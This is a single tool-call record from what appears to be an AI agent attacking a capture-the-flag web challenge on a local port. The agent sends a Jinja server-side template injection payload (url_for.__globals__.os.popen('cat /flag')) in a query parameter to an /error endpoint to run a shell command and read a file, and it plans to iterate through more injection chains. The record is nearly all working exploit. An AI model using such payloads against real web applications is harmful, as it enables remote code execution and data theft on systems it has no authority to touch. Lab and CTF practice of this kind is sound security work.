# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试url_for全局函数RCE链读取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 无flag则尝试get_flashed_messages或/profile端点","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4","https":"auto","keyword":"flag","method":"GET","query-params":"error_type={{url_for.__globals__.os.popen('cat /flag').read()}}\u0026error_message=test","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32788/error"},"human_readable_thought":"尝试url_for全局函数RCE链读取flag","identifier":"ssti_rce_url_for_chain","next_movements":[{"id":"ssti_rce_iterate","op":"doing"}]}
```

